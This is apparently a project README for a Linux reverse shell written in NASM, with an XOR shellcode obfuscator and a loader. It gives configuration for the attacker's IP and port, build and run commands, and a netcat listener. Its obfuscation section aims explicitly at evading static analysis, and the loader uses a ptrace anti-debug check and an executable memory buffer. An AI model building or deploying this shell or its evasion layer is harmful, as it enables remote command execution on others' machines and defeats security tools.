# A position independent reverse shell in NASM for Linux

The goal of this project is to create a simple reverse shell using **NASM** (Netwide Assembler) for Linux systems. A reverse shell is a type of shell where the target machine opens a connection to an attacking machine, allowing the attacker to execute commands on the target system.

Our `reverse_shell.asm` will connect to a remote listener, which can be set up using a command like `nc -lvnp 8080` listening on port 8080.

## Configuration

Before assembling, edit the two `%define` constants at the top of `reverse_shell.asm`:

```nasm
%define TARGET_IP   0x0100007F   ; 127.0.0.1 in little-endian dword
%define TARGET_PORT 0x901F       ; port 8080 in network byte order
```

To target a different host, convert the IP to a little-endian hex dword and the port to a big-endian (network byte order) hex word. For example, `192.168.1.10:4444` becomes:

```nasm
%define TARGET_IP   0x0A01A8C0   ; 192.168.1.10
%define TARGET_PORT 0x5C11       ; port 4444
```

## Compile and run

To compile the `reverse_shell.asm` file, you can use the following command:

```bash
nasm -f elf64 reverse_shell.asm -o reverse_shell.o
```

Then, link the object file to create the final executable:

```bash
ld reverse_shell.o -o reverse_shell
```

Finally, run the reverse shell:

```bash
./reverse_shell
```

## Explanation

The reverse shell consists of five key syscalls.

---

## Required Syscalls

| Syscall Name  | Purpose                                          | Syscall Number |
| :------------ | :----------------------------------------------- | :------------: |
| `sys_fork`    | Create a fork of the original process            |       57       |
| `sys_socket`  | Create a socket                                  |       41       |
| `sys_connect` | Connect to a remote server (our netcat listener) |       42       |
| `sys_dup2`    | Duplicate file descriptors                       |       33       |
| `sys_execve`  | Execute a program                                |       59       |

We use the `sys_fork` syscall to create a child process. This allows us to run the reverse shell in the background while still maintaining control of the original process. In our example we terminate the original process after forking.

We use the `sys_socket` syscall to create a socket file descriptor. This file descriptor will be used to establish a connection to the attacker's machine. Messages can be read from and sent to the attacker via this file descriptor.

With the `sys_connect` syscall, we connect to the attacker's machine on the specified port (8080 by default), which brings our socket file descriptor to life.

Now, the shell will use standard input, output, and error file descriptors (0, 1, and 2). However, we want to redirect these file descriptors to our socket so that any input, output, and errors go through the socket instead.

To achieve this, we use the `sys_dup2` syscall to duplicate our socket file descriptor to the standard file descriptors.

Last but not least, we use the `sys_execve` syscall to execute a shell (`/bin/sh`) with the socket file descriptor as its standard input/output/error.

### Optimised socket fd handling

The socket file descriptor returned by `sys_socket` is stored directly in `rbx` (a callee-saved register that is never clobbered by the Linux syscall ABI). This avoids the `sys_mmap` call that was previously used purely to hold the fd in memory, reducing the total syscall count by one and eliminating a memory round-trip on every `sys_dup2` and `sys_connect` invocation.

### Error handling

`sys_socket` and `sys_connect` are checked for failure: if either returns a negative value (errno), the child process exits cleanly rather than proceeding with an invalid file descriptor.

## Obfuscation

To make our reverse shell more difficult to detect, we can encrypt the shellcode using an XOR cipher. The shellcode is decrypted at runtime, making it harder for static analysis tools to identify it as malicious.

`obfuscater.py` reads a shellcode binary, XORs it with a configurable key, and outputs a NASM `db` directive ready to paste into `obfuscated_shell.asm`. It supports **multi-byte keys** applied cyclically (`key[i % key_len]`), providing stronger obfuscation than a single-byte key.

### Obfuscation workflow

1. Assemble and link `reverse_shell.asm`, then extract the `.text` section as a raw binary:

```bash
nasm -f elf64 reverse_shell.asm -o reverse_shell.o
ld reverse_shell.o -o reverse_shell
objcopy -O binary -j .text reverse_shell reverse_shell.bin
```

2. Run `obfuscater.py` with your chosen key (any even-length hex string):

```bash
python3 obfuscater.py --input reverse_shell.bin --key DEADBEEF
```

Example output:
```
; Payload length: 92, Key: DEADBEEF
db 0x9f, 0x57, ...
```

You can also write the output to a file:

```bash
python3 obfuscater.py --input reverse_shell.bin --key DEADBEEF --output payload.asm
```

3. In `obfuscated_shell.asm`, update three things:
   - `PAYLOAD_LEN equ N` — set to the payload length printed by the script
   - `KEY_LEN equ N` — set to the number of bytes in your key (`len(bytes.fromhex(key))`, e.g. 4 for `DEADBEEF`)
   - `xor_key db ...` — set to the raw key bytes (e.g. `0xDE, 0xAD, 0xBE, 0xEF`)
   - Replace the `db ...` payload line with the hex output from the script

4. Assemble the obfuscated loader:

```bash
nasm -f elf64 obfuscated_shell.asm -o obfuscated_shell.o
ld obfuscated_shell.o -o obfuscated_shell
```

### `obfuscater.py` CLI reference

```
usage: obfuscater.py [-h] [--input FILE] [--key HEX] [--output FILE]

  -i, --input   Input binary file (default: reverse_shell.bin)
  -k, --key     XOR key as a hex string, e.g. AA or DEADBEEF (default: AA)
  -o, --output  Write NASM db directive to this file instead of stdout
```

## Obfuscated loader explanation

`obfuscated_shell.asm` implements the following steps:

1. **Anti-debug** — calls `sys_ptrace(PTRACE_TRACEME)`. If a debugger is attached, ptrace returns a negative errno and the process exits immediately.
2. **PIC trampoline** — uses a `call decode_loop` / `pop r12` pattern to obtain the runtime address of the key and payload bytes without relying on fixed addresses.
3. **Key and payload separation** — `r13` holds the key base pointer; `r12` is advanced past the key bytes to point at the payload.
4. **mmap** — allocates a `PROT_READ | PROT_WRITE | PROT_EXEC` buffer to hold the decrypted shellcode.
5. **XOR decryption loop** — decrypts each payload byte using the rotating key (`key[i % KEY_LEN]`), writing the result into the mmap buffer.
6. **Jump** — transfers execution to the decrypted shellcode.
